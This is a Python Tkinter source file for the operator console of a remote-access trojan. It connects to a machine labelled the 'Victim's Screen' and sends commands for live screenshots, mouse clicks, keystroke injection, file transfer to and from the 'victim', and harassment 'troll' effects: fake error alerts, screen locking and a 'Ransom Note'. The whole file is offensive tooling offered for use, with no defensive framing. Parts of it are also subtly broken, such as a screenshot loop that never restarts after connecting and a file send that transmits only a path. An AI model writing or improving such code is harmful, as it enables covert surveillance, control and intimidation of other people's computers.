import tkinter as tk
from tkinter import ttk, filedialog, messagebox
import socket
import json
import base64
import threading
import io
from PIL import Image, ImageTk

class RemoteClient:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("🎮 Remote Control Client")
        self.root.geometry("1200x800")
        
        # Connection state
        self.conn = None
        self.host = None
        self.port = None
        self.screenshot_label = None
        self.screenshot_thread = None
        self.running = False
        
        # Create UI
        self.create_ui()
        
        # Start auto-screenshot loop
        self.start_screenshot_loop()
        
        self.root.mainloop()
    
    def create_ui(self):
        # Connection frame
        conn_frame = tk.Frame(self.root, bg='#2c3e50', height=60)
        conn_frame.pack(fill='x', side='top')
        
        tk.Label(conn_frame, text="IP Address:", font=('Arial', 12), bg='#2c3e50', fg='white').pack(side='left', padx=10)
        self.host_entry = tk.Entry(conn_frame, width=20, font=('Arial', 12))
        self.host_entry.pack(side='left', padx=5)
        self.host_entry.insert(0, '192.168.1.100')
        
        tk.Label(conn_frame, text="Port:", font=('Arial', 12), bg='#2c3e50', fg='white').pack(side='left', padx=10)
        self.port_entry = tk.Entry(conn_frame, width=8, font=('Arial', 12))
        self.port_entry.pack(side='left', padx=5)
        self.port_entry.insert(0, '9999')
        
        self.connect_btn = tk.Button(conn_frame, text="🔗 Connect", font=('Arial', 12), command=self.connect, bg='#27ae60', fg='white')
        self.connect_btn.pack(side='left', padx=10)
        
        self.status_label = tk.Label(conn_frame, text="Disconnected", font=('Arial', 12), bg='#2c3e50', fg='red')
        self.status_label.pack(side='left', padx=10)
        
        # Main content frame
        main_frame = tk.Frame(self.root, bg='#34495e')
        main_frame.pack(fill='both', expand=True, padx=10, pady=10)
        
        # Screen area
        screen_frame = tk.LabelFrame(main_frame, text="📺 Victim's Screen", font=('Arial', 14), bg='#34495e', fg='white')
        screen_frame.pack(side='left', fill='both', expand=True, padx=5)
        
        self.screenshot_label = tk.Label(screen_frame, text="Waiting for connection...", font=('Arial', 16), bg='black', fg='white')
        self.screenshot_label.pack(fill='both', expand=True)
        
        # Control panel
        control_frame = tk.Frame(main_frame, bg='#34495e', width=300)
        control_frame.pack(side='right', fill='y', padx=5)
        control_frame.pack_propagate(False)
        
        # Mouse controls
        mouse_frame = tk.LabelFrame(control_frame, text="🖱️ Mouse Control", font=('Arial', 12), bg='#34495e', fg='white')
        mouse_frame.pack(fill='x', pady=5, padx=5)
        
        tk.Button(mouse_frame, text="Click Left", command=lambda: self.send_command('mouse_click', {'button': 'left'}), bg='#e67e22', fg='white').pack(fill='x', pady=2)
        tk.Button(mouse_frame, text="Click Right", command=lambda: self.send_command('mouse_click', {'button': 'right'}), bg='#e67e22', fg='white').pack(fill='x', pady=2)
        
        # Keyboard controls
        key_frame = tk.LabelFrame(control_frame, text="⌨️ Keyboard", font=('Arial', 12), bg='#34495e', fg='white')
        key_frame.pack(fill='x', pady=5, padx=5)
        
        self.text_entry = tk.Entry(key_frame, font=('Arial', 10))
        self.text_entry.pack(fill='x', pady=2)
        tk.Button(key_frame, text="Type Text", command=self.type_text, bg='#3498db', fg='white').pack(fill='x', pady=2)
        tk.Button(key_frame, text="Press Enter", command=lambda: self.send_command('key_press', {'key': 'enter'}), bg='#3498db', fg='white').pack(fill='x', pady=2)
        
        # File transfer
        file_frame = tk.LabelFrame(control_frame, text="📁 File Transfer", font=('Arial', 12), bg='#34495e', fg='white')
        file_frame.pack(fill='x', pady=5, padx=5)
        
        tk.Button(file_frame, text="📤 Send File to Victim", command=self.send_file, bg='#9b59b6', fg='white').pack(fill='x', pady=2)
        tk.Button(file_frame, text="📥 Receive File from Victim", command=self.receive_file, bg='#9b59b6', fg='white').pack(fill='x', pady=2)
        
        # Troll effects
        troll_frame = tk.LabelFrame(control_frame, text="😈 Troll Effects", font=('Arial', 12), bg='#34495e', fg='white')
        troll_frame.pack(fill='x', pady=5, padx=5)
        
        tk.Button(troll_frame, text="📢 Show Alert", command=lambda: self.send_command('troll_alert', {'title': 'Error', 'message': 'Your PC is broken!'}), bg='#e74c3c', fg='white').pack(fill='x', pady=2)
        tk.Button(troll_frame, text="🔊 Play Sound", command=lambda: self.send_command('troll_sound'), bg='#e74c3c', fg='white').pack(fill='x', pady=2)
        tk.Button(troll_frame, text="🔒 Lock Screen", command=lambda: self.send_command('troll_lock'), bg='#e74c3c', fg='white').pack(fill='x', pady=2)
        tk.Button(troll_frame, text="📄 Ransom Note", command=lambda: self.send_command('troll_ransom'), bg='#e74c3c', fg='white').pack(fill='x', pady=2)
        tk.Button(troll_frame, text="🌍 Earthquake", command=lambda: self.send_command('troll_earthquake'), bg='#e74c3c', fg='white').pack(fill='x', pady=2)
    
    def connect(self):
        self.host = self.host_entry.get()
        self.port = int(self.port_entry.get())
        
        try:
            self.conn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.conn.connect((self.host, self.port))
            self.status_label.config(text=f"Connected to {self.host}", fg='green')
            self.running = True
            print(f"[CLIENT] Connected to {self.host}:{self.port}")
        except Exception as e:
            messagebox.showerror("Connection Error", f"Could not connect to {self.host}:{self.port}\n\n{e}")
            self.status_label.config(text="Disconnected", fg='red')
    
    def start_screenshot_loop(self):
        if not self.running or not self.conn:
            return
        
        try:
            # Send screenshot request
            self.conn.send(json.dumps({'action': 'screenshot'}).encode())
            
            # Receive response
            data = self.conn.recv(4096)
            if data:
                msg = json.loads(data.decode('utf-8'))
                if 'data' in msg:
                    img_data = base64.b64decode(msg['data'])
                    img = Image.open(io.BytesIO(img_data))
                    img = img.resize((400, 300), Image.Resampling.LANCZOS)
                    tk_img = ImageTk.PhotoImage(img)
                    self.screenshot_label.config(image=tk_img, text='')
                    self.screenshot_label.image = tk_img
        
        except Exception as e:
            print(f"[CLIENT] Screenshot error: {e}")
        
        if self.running:
            self.root.after(500, self.start_screenshot_loop)
    
    def send_command(self, action, params=None):
        if not self.conn:
            messagebox.showwarning("Not Connected", "Please connect first!")
            return
        
        msg = {'action': action}
        if params:
            msg.update(params)
        
        try:
            self.conn.send(json.dumps(msg).encode())
        except Exception as e:
            print(f"[CLIENT] Send error: {e}")
    
    def type_text(self):
        text = self.text_entry.get()
        self.send_command('type_text', {'text': text})
        self.text_entry.delete(0, tk.END)
    
    def send_file(self):
        file_path = filedialog.askopenfilename()
        if file_path:
            self.send_command('file_transfer', {'type': 'send', 'path': file_path, 'name': file_path.split('/')[-1]})
    
    def receive_file(self):
        self.send_command('file_transfer', {'type': 'receive'})

if __name__ == '__main__':
    client = RemoteClient()